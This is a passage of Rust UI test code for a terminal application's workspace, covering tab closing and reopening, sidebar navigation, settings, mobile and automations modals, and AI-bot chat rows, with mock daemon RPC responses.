                s.layout.set_session(pane, session);
                cx.notify();
            });
        });
        cx.run_until_parked();
        assert_eq!(layout_of(&view, cx).active(), if middle { 2 } else { 1 });
        if middle {
            let bounds = cx.debug_bounds("session-tab-2").unwrap();
            cx.simulate_mouse_down(bounds.center(), MouseButton::Middle, Modifiers::default());
            cx.simulate_mouse_up(bounds.center(), MouseButton::Middle, Modifiers::default());
        } else {
            let bounds = cx.debug_bounds("close-tab-1").unwrap();
            cx.simulate_click(bounds.center(), Modifiers::default());
        }
        cx.run_until_parked();
        assert!(!layout_of(&view, cx).visible().contains(&pane));
        assert_eq!(
            cx.update(|_, cx| view.read(cx).closed_sessions.last().copied()),
            Some(session)
        );
        cx.simulate_keystrokes("cmd-shift-t");
        let reopened = layout_of(&view, cx);
        assert_ne!(
            reopened.session(reopened.active_tab().focused),
            Some(session),
            "closed session is gone, not reattached"
        );
    }
}

/// 설정 화면에 가려진 터미널은 보고 있는 세션으로 취급하지 않는다.
#[gpui::test]
fn settings_page_keeps_hidden_terminal_completion_unread(cx: &mut TestAppContext) {
    use krill_proto::{
        SessionId,
        control::{AgentState, AgentStatus},
    };
    #[derive(Clone)]
    struct Dynamic(Arc<std::sync::Mutex<sidebar::Snapshot>>);
    impl sidebar::Source for Dynamic {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(self.0.lock().unwrap().clone())
        }
    }
    let source = Dynamic(Arc::new(std::sync::Mutex::new(sidebar::Snapshot {
        sessions: vec![sidebar::Session {
            id: SessionId(799),
            status: AgentStatus {
                state: AgentState::Working,
                ..AgentStatus::UNKNOWN
            },
            worktree: None,
            cwd: None,
            account: None,
        }],
        ..sidebar::Snapshot::default()
    })));
    let (view, cx) = open(cx, state_path("settings-unread"));
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let pane = s.layout.active_tab().focused;
            s.change(false, cx, |l| {
                l.set_session(pane, SessionId(799));
            });
            s.sidebar
                .update(cx, |sb, cx| sb.connect_source(Arc::new(source.clone()), cx));
        });
    });
    cx.run_until_parked();
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.open_settings(
                krill_app_core::settings::AdminTab::Appearance,
                Some(window),
                cx,
            );
        });
    });
    cx.run_until_parked();
    source.0.lock().unwrap().sessions[0].status.state = AgentState::Done;
    cx.executor().advance_clock(Duration::from_millis(501));
    cx.run_until_parked();
    assert!(cx.update(|_, cx| view.read(cx).sidebar.read(cx).is_unread(SessionId(799))));
    cx.update(|window, cx| view.update(cx, |s, cx| s.close_settings(Some(window), cx)));
    cx.run_until_parked();
    assert!(!cx.update(|_, cx| view.read(cx).sidebar.read(cx).is_unread(SessionId(799))));
}

/// 기본 탭(마지막 남은 탭)도 닫기 버튼·단축키로 모두 닫혀 탭 0개 상태가 되고, 새 세션을 자동 생성하지 않는다.
#[gpui::test]
fn default_tab_can_be_closed_leaving_zero_tabs(cx: &mut TestAppContext) {
    let path = state_path("close-default-tab");
    let (view, cx) = open(cx, path.clone());
    let session = krill_proto::SessionId(801);
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let pane = s.layout.active_tab().focused;
            s.layout.set_session(pane, session);
            cx.notify();
        });
    });
    cx.run_until_parked();

    // 기본 탭 닫기 버튼 클릭 → 탭 0개, 살아 있는 연결 0개.
    let close_btn = cx.debug_bounds("close-tab-0").expect("close-tab-0 button");
    cx.simulate_click(close_btn.center(), Modifiers::default());
    cx.run_until_parked();
    let empty = layout_of(&view, cx);
    assert!(empty.tabs().is_empty());
    assert!(empty.visible().is_empty());
    assert!(cx.update(|_, cx| view.read(cx).live.is_empty()));
    assert_eq!(Layout::load(&path).unwrap(), empty);

    // 빈 탭 상태에서 닫기·탭 순환 단축키를 눌러도 패닉이나 유령 탭이 생기지 않는다.
    // ⌘W는 빈 작업 공간에서 창을 닫으므로(K11) 여기서는 누르지 않는다
    // (`cmd_w_in_empty_workspace_closes_window`가 따로 본다).
    cx.simulate_keystrokes("cmd-shift-w cmd-shift-] cmd-shift-[");
    cx.run_until_parked();
    assert!(layout_of(&view, cx).tabs().is_empty());

    // 닫은 탭 세션은 데몬에서 끝났으므로 Cmd+Shift+T는 새 탭을 연다.
    cx.simulate_keystrokes("cmd-shift-t");
    cx.run_until_parked();
    let reopened = layout_of(&view, cx);
    assert_eq!(reopened.tabs().len(), 1);
    assert_ne!(
        reopened.session(reopened.active_tab().focused),
        Some(session)
    );

    // Cmd+W로 다시 마지막 탭을 닫을 수 있다.
    cx.simulate_keystrokes("cmd-w");
    cx.run_until_parked();
    assert!(layout_of(&view, cx).tabs().is_empty());
}

/// 구현된 아티팩트·대시보드·자동화·모바일을 표시하고 없는 기능은 표기하지 않는다.
#[gpui::test]
fn sidebar_nav_shows_only_implemented_agent_dashboard(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("sidebar-nav-items"));
    cx.run_until_parked();
    // CI(영어 시스템)와 같은 배치로 검사한다.
    cx.update(|window, cx| {
        krill_app_core::settings::set_language(krill_app_core::i18n::Language::En, cx);
        window.draw(cx).clear(cx);
    });
    cx.run_until_parked();

    assert!(
        cx.debug_bounds("nav-agent-dashboard").is_some(),
        "implemented Agent Dashboard nav item must be rendered"
    );
    assert!(cx.debug_bounds("nav-artifacts").is_some());
    assert!(cx.debug_bounds("nav-automations").is_some());
    for unimplemented in ["nav-tasks", "nav-skills"] {
        assert!(
            cx.debug_bounds(unimplemented).is_none(),
            "unimplemented sidebar nav item {unimplemented} must not be rendered"
        );
    }

    let automations = cx.debug_bounds("nav-automations").unwrap();
    cx.simulate_click(automations.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("automations-page").is_some());
    assert!(cx.debug_bounds("sidebar-column").is_some());
    let close = cx.debug_bounds("automations-close").unwrap();
    cx.simulate_click(close.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("automations-page").is_none());

    // show_automations_button = false 설정 시 사이드바에서 '자동화' 행이 완전히 사라져야 한다(중복 렌더링 회귀 방지).
    cx.update(|_, cx| {
        krill_app_core::settings::edit(cx, |s| {
            s.show_automations_button = false;
        });
    });
    cx.run_until_parked();
    assert!(
        cx.debug_bounds("nav-automations").is_none(),
        "nav-automations must be hidden when show_automations_button is false"
    );
    cx.update(|_, cx| {
        krill_app_core::settings::edit(cx, |s| {
            s.show_automations_button = true;
        });
    });
    cx.run_until_parked();
    assert!(cx.debug_bounds("nav-automations").is_some());

    // 'Krill 모바일'은 터미널 화면 위 모달로 모바일 페이지를 연다.
    let mobile = cx.debug_bounds("nav-mobile").unwrap();
    cx.simulate_click(mobile.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("admin-modal").is_some());
    assert!(cx.debug_bounds("mobile-page").is_some());
    assert!(cx.debug_bounds("mobile-page-phone").is_some());
    assert!(cx.debug_bounds("sidebar-column").is_some());
    assert!(cx.debug_bounds("terminal-surface").is_some());
    assert!(cx.debug_bounds("admin-sidebar").is_none());
    cx.update(|_, cx| {
        let settings = view.read(cx).settings().cloned().unwrap();
        assert_eq!(
            settings.read(cx).tab(),
            krill_app_core::settings::AdminTab::Mobile
        );
        assert!(settings.read(cx).mobile_page());
    });

    // 모바일 단독 페이지에서 일반 설정으로 이동한 뒤 navigate_back 시 mobile_page()가 true로 복원된다.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.open_settings(krill_app_core::settings::AdminTab::Appearance, None, cx);
            assert!(!s.mobile_page_open(cx));
            assert!(s.navigate_back(None, cx));
            assert!(s.mobile_page_open(cx));
            let settings = s.settings().unwrap().read(cx);
            assert_eq!(settings.tab(), krill_app_core::settings::AdminTab::Mobile);
            assert!(settings.mobile_page());
        });
    });
    cx.run_until_parked();
    assert!(cx.debug_bounds("mobile-page").is_some());

    // '기기 관리'는 전체 설정의 모바일 탭으로 넘어간다.
    // 페이지는 스크롤된다. 영어 라벨은 줄바꿈으로 길어져 버튼이 모달 아래로 밀리므로, 보이게 스크롤한 뒤 누른다.
    let modal = cx.debug_bounds("admin-modal").unwrap();
    let mut manage = cx.debug_bounds("mobile-page-manage").unwrap();
    for _ in 0..20 {
        if manage.bottom() <= modal.bottom() {
            break;
        }
        cx.simulate_event(gpui::ScrollWheelEvent {
            position: modal.center(),
            delta: gpui::ScrollDelta::Pixels(gpui::point(px(0.), px(-100.))),
            modifiers: Modifiers::default(),
            touch_phase: gpui::TouchPhase::Moved,
        });
        cx.run_until_parked();
        manage = cx.debug_bounds("mobile-page-manage").unwrap();
    }
    assert!(
        manage.bottom() <= modal.bottom(),
        "manage button must scroll into the modal: {manage:?} {modal:?}"
    );
    cx.simulate_click(manage.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("mobile-page").is_none());
    assert!(cx.debug_bounds("admin-section-mobile").is_some());

    // 다시 페이지로 열고 닫기 버튼으로 워크스페이스에 돌아온다.
    cx.update(|window, cx| view.update(cx, |s, cx| s.open_mobile_page(Some(window), cx)));
    cx.run_until_parked();
    let close = cx.debug_bounds("mobile-page-close").unwrap();
    cx.simulate_click(close.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("mobile-page").is_none());
    cx.update(|_, cx| assert!(view.read(cx).settings().is_none()));
}

#[gpui::test]
fn nav_mobile_can_be_hidden_from_hover_button_toolbar_and_opened_from_palette_without_restoring(
    cx: &mut TestAppContext,
) {
    let (view, cx) = open(cx, state_path("nav-mobile-hide"));
    cx.simulate_resize(gpui::size(px(1400.), px(900.)));
    cx.run_until_parked();

    assert!(cx.debug_bounds("nav-mobile").is_some());
    let hide = cx
        .debug_bounds("nav-mobile-hide")
        .expect("nav-mobile-hide button must exist");
    // 오른쪽 숨기기 버튼 클릭 시 모바일 모달이 열리지 않고 사이드바 항목만 숨겨진다.
    cx.simulate_click(hide.center(), Modifiers::default());
    cx.run_until_parked();
    cx.update(|_, cx| assert!(!krill_app_core::settings::current(cx).show_mobile_button));
    assert!(cx.debug_bounds("mobile-page").is_none());
    assert!(cx.debug_bounds("nav-mobile").is_none());

    // 명령 팔레트의 'Krill 모바일 열기'는 숨겨둔 설정을 강제로 true로 되돌리지 않고 페이지만 연다.
    cx.update(|window, cx| {
        let (actions, _) = Shell::palette_entries(cx);
        assert!(
            actions
                .iter()
                .any(|a| a.kind == jump::ActionKind::OpenMobile)
        );
        view.update(cx, |s, cx| {
            s.run_palette_action(jump::ActionKind::OpenMobile, window, cx);
        });
    });
    cx.run_until_parked();
    assert!(cx.debug_bounds("mobile-page").is_some());
    assert!(cx.debug_bounds("nav-mobile").is_none());
    cx.update(|_, cx| assert!(!krill_app_core::settings::current(cx).show_mobile_button));

    // 모바일 페이지 우상단 툴바 토글 버튼으로 사이드바에 다시 표시한다.
    let toggle = cx
        .debug_bounds("mobile-page-sidebar-toggle")
        .expect("mobile-page-sidebar-toggle must exist");
    cx.simulate_click(toggle.center(), Modifiers::default());
    cx.run_until_parked();
    cx.update(|_, cx| assert!(krill_app_core::settings::current(cx).show_mobile_button));
    assert!(cx.debug_bounds("nav-mobile").is_some());

    // 모달을 닫고 nav-mobile 가운데를 누르면 기존처럼 모바일 페이지가 열린다.
    let close = cx.debug_bounds("mobile-page-close").unwrap();
    cx.simulate_click(close.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("mobile-page").is_none());

    let mobile = cx.debug_bounds("nav-mobile").unwrap();
    cx.simulate_click(mobile.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("mobile-page").is_some());
}

#[gpui::test]
fn artifacts_open_the_library_by_default_and_back_preserves_the_workspace(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("artifacts-default"));
    cx.simulate_resize(gpui::size(px(1400.), px(900.)));
    let before = layout_of(&view, cx);
    let nav = cx.debug_bounds("nav-artifacts").unwrap();
    cx.simulate_click(nav.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("artifacts-modal").is_some());
    assert!(cx.debug_bounds("artifact-list").is_some());
    assert!(cx.debug_bounds("admin-modal").is_none());
    assert!(cx.debug_bounds("terminal-surface").is_some());
    assert!(cx.debug_bounds("session-tab-0").is_some());
    cx.update(|_, cx| {
        let shell = view.read(cx);
        assert!(shell.focused_local_session().is_none());
        assert_eq!(shell.layout, before);
        assert_eq!(shell.nav_history.entries.last(), Some(&NavEntry::Artifacts));
    });
    cx.simulate_keystrokes("cmd-d");
    assert_eq!(
        layout_of(&view, cx),
        before,
        "library shortcuts must not split the terminal under the modal"
    );
    let back = cx.debug_bounds("artifacts-close").unwrap();
    cx.simulate_click(back.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("artifacts-modal").is_none());
    assert_eq!(layout_of(&view, cx), before);

    // Opening Settings replaces the artifacts modal; Back returns to it.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.open_artifacts(Some(window), cx);
            s.open_settings(krill_app_core::settings::AdminTab::Appearance, None, cx);
        });
    });
    cx.run_until_parked();
    assert!(cx.debug_bounds("admin-modal").is_some());
    assert!(cx.debug_bounds("artifacts-modal").is_none());
    cx.update(|_, cx| view.update(cx, |s, cx| assert!(s.navigate_back(None, cx))));
    cx.run_until_parked();
    assert!(cx.debug_bounds("artifacts-modal").is_some());
    assert!(cx.debug_bounds("admin-modal").is_none());
    cx.simulate_keystrokes("escape");
    cx.run_until_parked();
    assert!(cx.debug_bounds("artifacts-modal").is_none());
    assert_eq!(layout_of(&view, cx), before);
}

#[gpui::test]
fn automations_open_from_sidebar_and_back_preserves_the_workspace(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("automations-default"));
    cx.simulate_resize(gpui::size(px(1400.), px(900.)));
    let before = layout_of(&view, cx);
    let nav = cx.debug_bounds("nav-automations").unwrap();
    cx.simulate_click(nav.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("automations-modal").is_some());
    assert!(cx.debug_bounds("automations-empty").is_some());
    assert!(cx.debug_bounds("terminal-surface").is_some());
    assert!(cx.debug_bounds("session-tab-0").is_some());
    let new = cx.debug_bounds("automations-new-btn").unwrap();
    cx.simulate_click(new.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(
        cx.debug_bounds("automations-editor-modal").is_some(),
        "the editor dialog opens on top of the automations modal"
    );
    cx.simulate_keystrokes("escape");
    cx.run_until_parked();
    assert!(cx.debug_bounds("automations-editor-modal").is_none());
    assert!(cx.debug_bounds("automations-modal").is_some());
    cx.update(|_, cx| {
        let shell = view.read(cx);
        assert_eq!(shell.layout, before);
        assert_eq!(
            shell.nav_history.entries.last(),
            Some(&NavEntry::Automations)
        );
    });
    let back = cx.debug_bounds("automations-close").unwrap();
    cx.simulate_click(back.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("automations-page").is_none());
    assert_eq!(layout_of(&view, cx), before);

    cx.update(|window, cx| {
        view.update(cx, |s, cx| s.open_automations(Some(window), cx));
    });
    cx.run_until_parked();
    assert!(cx.debug_bounds("automations-page").is_some());
    cx.update(|_, cx| {
        view.update(cx, |s, cx| s.close_settings(None, cx));
    });
    cx.run_until_parked();
    assert!(cx.debug_bounds("automations-page").is_none());

    let nav = cx.debug_bounds("nav-automations").unwrap();
    cx.simulate_click(nav.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("automations-modal").is_some());
    cx.update(|window, cx| view.update(cx, |s, cx| s.open_artifacts(Some(window), cx)));
    cx.run_until_parked();
    assert!(cx.debug_bounds("artifacts-modal").is_some());
    assert!(
        cx.debug_bounds("automations-modal").is_none(),
        "opening one modal replaces the other"
    );
    let modal = cx.debug_bounds("artifacts-modal").unwrap();
    cx.simulate_click(
        point(modal.left() / 2., modal.center().y),
        Modifiers::default(),
    );
    cx.run_until_parked();
    assert!(
        cx.debug_bounds("artifacts-modal").is_none(),
        "a backdrop click closes the modal"
    );
    assert_eq!(layout_of(&view, cx), before);
}

fn section_bot(
    id: &str,
    name: &str,
    sessions: Vec<krill_proto::bots::BotSessionSummary>,
) -> krill_bots_ui::bots::SidebarBot {
    let mut cfg = krill_proto::bots::BotConfig::new(
        krill_proto::bots::BotId::new(id).unwrap(),
        name,
        "claude",
        1_700_000_000_000,
    )
    .unwrap();
    cfg.avatar = Some("B1".to_owned());
    let mut row = krill_bots_ui::bots::rpc::sidebar_snapshot(&[cfg], &[], &[], &sessions)
        .bots
        .remove(0);
    row.sessions = sessions;
    row
}

fn live_chat(bot: &str, sid: u64, link: Option<&str>) -> krill_proto::bots::BotSessionSummary {
    krill_proto::bots::BotSessionSummary {
        session_id: SessionId(sid),
        bot_id: krill_proto::bots::BotId::new(bot).unwrap(),
        link_id: link.map(str::to_owned),
        pid: 1,
        live: true,
        working: false,
        label: "Slack thread".to_owned(),
        created_at_ms: 1_700_000_000_000,
        kind: if link.is_some() {
            krill_proto::bots::BotSessionKind::External
        } else {
            krill_proto::bots::BotSessionKind::Home
        },
        last_error: None,
        last_message: None,
        last_activity_at_ms: 0,
        engine_mode: krill_proto::bots::BotEngineMode::Pty,
        lifecycle: krill_proto::bots::BotSessionLifecycle::Live,
        active_agent_id: None,
        staged_agent_id: None,
    }
}

#[gpui::test]
fn sidebar_bots_section_lays_out_like_orca_and_opens_home_chat(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("bots-sidebar-section"));
    cx.simulate_resize(gpui::size(px(1400.), px(900.)));
    // Before the list arrives there is no invitation to make a first bot.
    assert!(cx.debug_bounds("bots-section-header").is_some());
    assert!(cx.debug_bounds("bots-empty-card").is_none());
    cx.update(|_, cx| {
        view.update(cx, |s, cx| s.apply_sidebar_bots(0, Vec::new(), cx));
    });
    cx.run_until_parked();
    // No bots: Orca's "Meet your AI teammate" card, and no old "Bots" nav row.
    assert!(cx.debug_bounds("bots-empty-card").is_some());
    assert!(cx.debug_bounds("nav-bots").is_none());

    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let mut a = section_bot(
                "bot-a",
                "Release bot",
                vec![
                    live_chat("bot-a", 77, None),
                    live_chat("bot-a", 78, Some("slack:C1")),
                ],
            );
            a.attention = 2;
            let mut b = section_bot("bot-b", "Paused bot", Vec::new());
            b.paused = true;
            s.sidebar_bots = vec![a, b];
            cx.notify();
        });
    });
    cx.run_until_parked();
    assert!(cx.debug_bounds("bots-empty-card").is_none());
    let row = cx.debug_bounds("bot-row-bot-a").unwrap();
    assert!(cx.debug_bounds("bot-row-bot-b").is_some());
    // Single-chat-per-bot: sidebar bots render as a single row with no sub-chat tree or fold button.
    assert!(cx.debug_bounds("bot-chat-77").is_none());
    assert!(cx.debug_bounds("bot-chat-78").is_none());
    assert!(cx.debug_bounds("bot-fold-bot-a").is_none());

    // Clicking the bot opens its live Home Chat as a single chat view (no modal, no top tab bar).
    cx.simulate_click(row.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("bots-modal").is_none());
    assert!(cx.debug_bounds("titlebar").is_none());
    cx.update(|_, cx| {
        assert_eq!(view.read(cx).focused_local_session(), Some(SessionId(77)));
    });

    // The title folds the whole section into a face pile.
    let title = cx.debug_bounds("bots-section-title").unwrap();
    cx.simulate_click(title.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("bot-row-bot-a").is_none());
    assert!(cx.debug_bounds("bots-collapsed-bot-a").is_some());
}

#[gpui::test]
fn new_bot_dialog_creates_with_mascot_and_opens_home_chat_with_first_run(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("bots-new-dialog"));
    cx.simulate_resize(gpui::size(px(1400.), px(900.)));
    let requests: Arc<std::sync::Mutex<Vec<krill_proto::bots::BotRpcRequest>>> = Arc::default();
    let seen = requests.clone();
    // Like krilld, a created bot is in the next bot list.
    let made: Arc<std::sync::Mutex<Vec<krill_proto::bots::BotConfig>>> = Arc::default();
    let rpc: krill_bots_ui::bots::BotRpcCall = Arc::new(move |req| {
        use krill_proto::bots::{BotConfig, BotId, BotRpcRequest, BotRpcResponse};
        seen.lock().unwrap().push(req.clone());
        let inner = match req {
            BotRpcRequest::WithCapabilities { request, .. } => request.as_ref(),
            other => other,
        };
        Ok(match inner {
            BotRpcRequest::CreateBotV2(p) => {
                let mut cfg = BotConfig::new(
                    BotId::new("bot-new").unwrap(),
                    &p.base.name,
                    &p.base.agent_id,
                    1_700_000_000_000,
                )
                .unwrap();
                cfg.avatar.clone_from(&p.base.avatar);
                cfg.avatar_color.clone_from(&p.avatar_color);
                made.lock().unwrap().push(cfg.clone());
                BotRpcResponse::Bot(Box::new(cfg))
            }
            BotRpcRequest::StartBotSession { bot_id, .. } => BotRpcResponse::SessionStarted {
                bot_id: bot_id.clone(),
                session_id: SessionId(501),
                pid: 9,
            },
            BotRpcRequest::ListBots => BotRpcResponse::Bots(made.lock().unwrap().clone()),
            _ => BotRpcResponse::Ok,
        })
    });
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.bot_rpc_override = Some(rpc);
            s.apply_sidebar_bots(0, Vec::new(), cx);
        });
    });
    cx.run_until_parked();

    let create = cx.debug_bounds("bots-empty-create").unwrap();
    cx.simulate_click(create.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("new-bot-dialog").is_some());
    assert!(cx.debug_bounds("new-bot-picture-btn").is_some());
    assert!(cx.debug_bounds("new-bot-runs-on-fields").is_some());
    assert!(
        cx.debug_bounds("new-bot-start-from-template").is_some(),
        "an empty form offers templates"
    );

    // Type a name (the field has focus), open the picture popover to pick a background, create with the keyboard.
    cx.simulate_input("Krill helper");
    cx.run_until_parked();
    assert!(
        cx.debug_bounds("new-bot-start-from-template").is_none(),
        "typing hides the template link like Orca"
    );
    let pic_btn = cx.debug_bounds("new-bot-picture-btn").unwrap();
    cx.simulate_click(pic_btn.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("new-bot-carousel").is_some());
    let ink = cx.debug_bounds("new-bot-swatch-1f2126").unwrap();
    cx.simulate_click(ink.center(), Modifiers::default());
    cx.run_until_parked();
    cx.simulate_keystrokes("cmd-enter");
    cx.run_until_parked();

    assert!(cx.debug_bounds("new-bot-dialog").is_none());
    let reqs = requests.lock().unwrap().clone();
    let created = reqs
        .iter()
        .find_map(|r| match r {
            krill_proto::bots::BotRpcRequest::CreateBotV2(p) => Some(p.clone()),
            _ => None,
        })
        .expect("Create bot reached the daemon");
    assert_eq!(created.base.name, "Krill helper");
    assert_eq!(created.base.agent_id, "claude");
    assert!(
        created
            .base
            .avatar
            .as_deref()
            .and_then(krill_bots_ui::bots::avatar::mascot_id)
            .is_some(),
        "a mascot face is saved"
    );
    assert_eq!(created.avatar_color.as_deref(), Some("#1f2126"));
    // The chat opens empty: no kickoff turn, the bot first answers its owner's first message.
    assert!(reqs.iter().any(|r| {
        let inner = match r {
            krill_proto::bots::BotRpcRequest::WithCapabilities { request, .. } => request.as_ref(),
            other => other,
        };
        matches!(
            inner,
            krill_proto::bots::BotRpcRequest::StartBotSession { prompt: None, .. }
        )
    }));
    cx.update(|_, cx| {
        let s = view.read(cx);
        assert_eq!(s.focused_local_session(), Some(SessionId(501)));
        assert!(s.sidebar_bots.iter().any(|b| b.name == "Krill helper"));
    });
}

#[gpui::test]
fn a_bot_made_on_another_computer_runs_there(cx: &mut TestAppContext) {
    use krill_proto::bots::{BotConfig, BotId, BotRpcRequest, BotRpcResponse};
    let (view, cx) = open(cx, state_path("bots-new-remote"));
    let recorder =
        |log: Arc<std::sync::Mutex<Vec<BotRpcRequest>>>| -> krill_bots_ui::bots::BotRpcCall {
            Arc::new(move |req| {
                log.lock().unwrap().push(req.clone());
                // Refuse the start: which daemon was asked is the point, not attaching a remote pane.
                let inner = match req {
                    BotRpcRequest::WithCapabilities { request, .. } => request.as_ref(),
                    other => other,
                };
                Ok(match inner {
                    BotRpcRequest::StartBotSession { .. } => BotRpcResponse::Error("test".into()),
                    _ => BotRpcResponse::Ok,
                })
            })
        };
    let here: Arc<std::sync::Mutex<Vec<BotRpcRequest>>> = Arc::default();
    let studio_log: Arc<std::sync::Mutex<Vec<BotRpcRequest>>> = Arc::default();
    let studio = krill_app_core::hosts::HostId::Remote("iroh:studio".into());
    let bot = BotConfig::new(BotId::new("bot-far").unwrap(), "Far", "claude", 1).unwrap();
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.bot_rpc_override = Some(recorder(here.clone()));
            s.bot_rpc_overrides
                .insert(studio.clone(), recorder(studio_log.clone()));
            s.on_new_bot_event(
                &krill_bots_ui::bots::new_bot::Event::Created {
                    bot: Box::new(bot),
                    warning: None,
                    host: studio.clone(),
                    kickoff: None,
                },
                window,
                cx,
            );
        });
    });
    cx.run_until_parked();
    let started_on_studio = studio_log.lock().unwrap().iter().any(|r| {
        let inner = match r {
            BotRpcRequest::WithCapabilities { request, .. } => request.as_ref(),
            other => other,
        };
        matches!(inner, BotRpcRequest::StartBotSession { .. })
    });
    assert!(
        started_on_studio,
        "its chat starts on the computer it was made on"
    );
    assert!(
        !here
            .lock()
            .unwrap()
            .iter()
            .any(|r| matches!(r, BotRpcRequest::StartBotSession { .. }))
    );
    cx.update(|_, cx| assert_eq!(view.read(cx).launch_host, studio));
}

#[gpui::test]
fn bot_rows_start_one_home_chat_and_explain_a_paused_bot(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("bots-row-guards"));
    cx.simulate_resize(gpui::size(px(1400.), px(900.)));
    let starts = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let seen = starts.clone();
    let rpc: krill_bots_ui::bots::BotRpcCall = Arc::new(move |req| {
        use krill_proto::bots::{BotRpcRequest, BotRpcResponse};
        let inner = match req {
            BotRpcRequest::WithCapabilities { request, .. } => request.as_ref(),
            other => other,
        };
        Ok(match inner {
            BotRpcRequest::StartBotSession { bot_id, .. } => {
                seen.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
                BotRpcResponse::SessionStarted {
                    bot_id: bot_id.clone(),
                    session_id: SessionId(610),
                    pid: 3,
                }
            }
            _ => BotRpcResponse::Ok,
        })
    });
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.bot_rpc_override = Some(rpc);
            let mut paused = section_bot("bot-p", "Paused bot", Vec::new());
            paused.paused = true;
            s.apply_sidebar_bots(
                0,
                vec![section_bot("bot-a", "Idle bot", Vec::new()), paused],
                cx,
            );
        });
    });
    cx.run_until_parked();

    // Two quick clicks start one Home Chat, and the second click focuses it.
    let row = cx.debug_bounds("bot-row-bot-a").unwrap();
    cx.simulate_click(row.center(), Modifiers::default());
    cx.simulate_click(row.center(), Modifiers::default());
    cx.run_until_parked();
    assert_eq!(starts.load(std::sync::atomic::Ordering::SeqCst), 1);
    cx.update(|_, cx| {
        assert_eq!(view.read(cx).focused_local_session(), Some(SessionId(610)));
    });
    assert!(
        cx.debug_bounds("bot-chat-610").is_none(),
        "single-chat sidebar must not expand sub-chat rows under the bot"
    );
    let row = cx.debug_bounds("bot-row-bot-a").unwrap();
    cx.simulate_click(row.center(), Modifiers::default());
    cx.run_until_parked();
    assert_eq!(starts.load(std::sync::atomic::Ordering::SeqCst), 1);

    // A paused bot with no live chat says so instead of asking krilld.
    let paused = cx.debug_bounds("bot-row-bot-p").unwrap();
    cx.simulate_click(paused.center(), Modifiers::default());
    cx.run_until_parked();
    assert_eq!(starts.load(std::sync::atomic::Ordering::SeqCst), 1);
    cx.update(|_, cx| assert!(view.read(cx).notice.is_some()));
}

fn needs_you_item(bot_id: &krill_proto::bots::BotId) -> krill_proto::bots::BotItem {
    krill_proto::bots::BotItem {
        uid: format!("{}-item", bot_id.as_str()),
        number: 1,
        owner_bot_id: bot_id.clone(),
        title: "Pick a release day".to_owned(),
        description: None,
        done_means: None,
        status: krill_proto::bots::BotItemStatus::NeedsYou,
        close_note: None,
        links: Vec::new(),
        events: Vec::new(),
        snoozed_until_ms: None,
        version: 1,
        last_activity_at_ms: 1_700_000_000_000,
        created_at_ms: 1_700_000_000_000,
        updated_at_ms: 1_700_000_000_000,
        closed_at_ms: None,
        waiting_reason: None,
        waiting_since_ms: None,
    }
}

#[gpui::test]
fn bot_page_right_sidebar_has_home_connectors_chats_and_files(cx: &mut TestAppContext) {
    use krill_proto::bots::{BotConfig, BotId, BotRpcRequest, BotRpcResponse};
    let (view, cx) = open(cx, state_path("bots-right-panel"));
    cx.simulate_resize(gpui::size(px(1400.), px(900.)));
    let chats = vec![
        live_chat("bot-a", 77, None),
        live_chat("bot-a", 78, Some("slack:C1")),
    ];
    let requests: Arc<std::sync::Mutex<Vec<BotRpcRequest>>> = Arc::default();
    let seen = requests.clone();
    let listed = chats.clone();
    let config = |id: &str, name: &str| {
        let mut cfg =
            BotConfig::new(BotId::new(id).unwrap(), name, "claude", 1_700_000_000_000).unwrap();
        cfg.avatar = Some("B1".to_owned());
        cfg
    };
    let known = Arc::new(std::sync::Mutex::new(vec![config("bot-a", "Release bot")]));
    let daemon_bots = known.clone();
    let rpc: krill_bots_ui::bots::BotRpcCall = Arc::new(move |req| {
        seen.lock().unwrap().push(req.clone());
        let inner = match req {
            BotRpcRequest::WithCapabilities { request, .. } => request.as_ref(),
            other => other,
        };
        Ok(match inner {
            BotRpcRequest::ListBots => BotRpcResponse::Bots(daemon_bots.lock().unwrap().clone()),
            BotRpcRequest::ListItems { bot_id, .. } => {
                BotRpcResponse::Items(bot_id.iter().map(needs_you_item).collect())
            }
            BotRpcRequest::ConnectorStatus { .. } => BotRpcResponse::ConnectorStatuses(Vec::new()),
            BotRpcRequest::ListAccessRequests { .. } => BotRpcResponse::AccessRequests(Vec::new()),
            BotRpcRequest::ToolRelayStatus => {
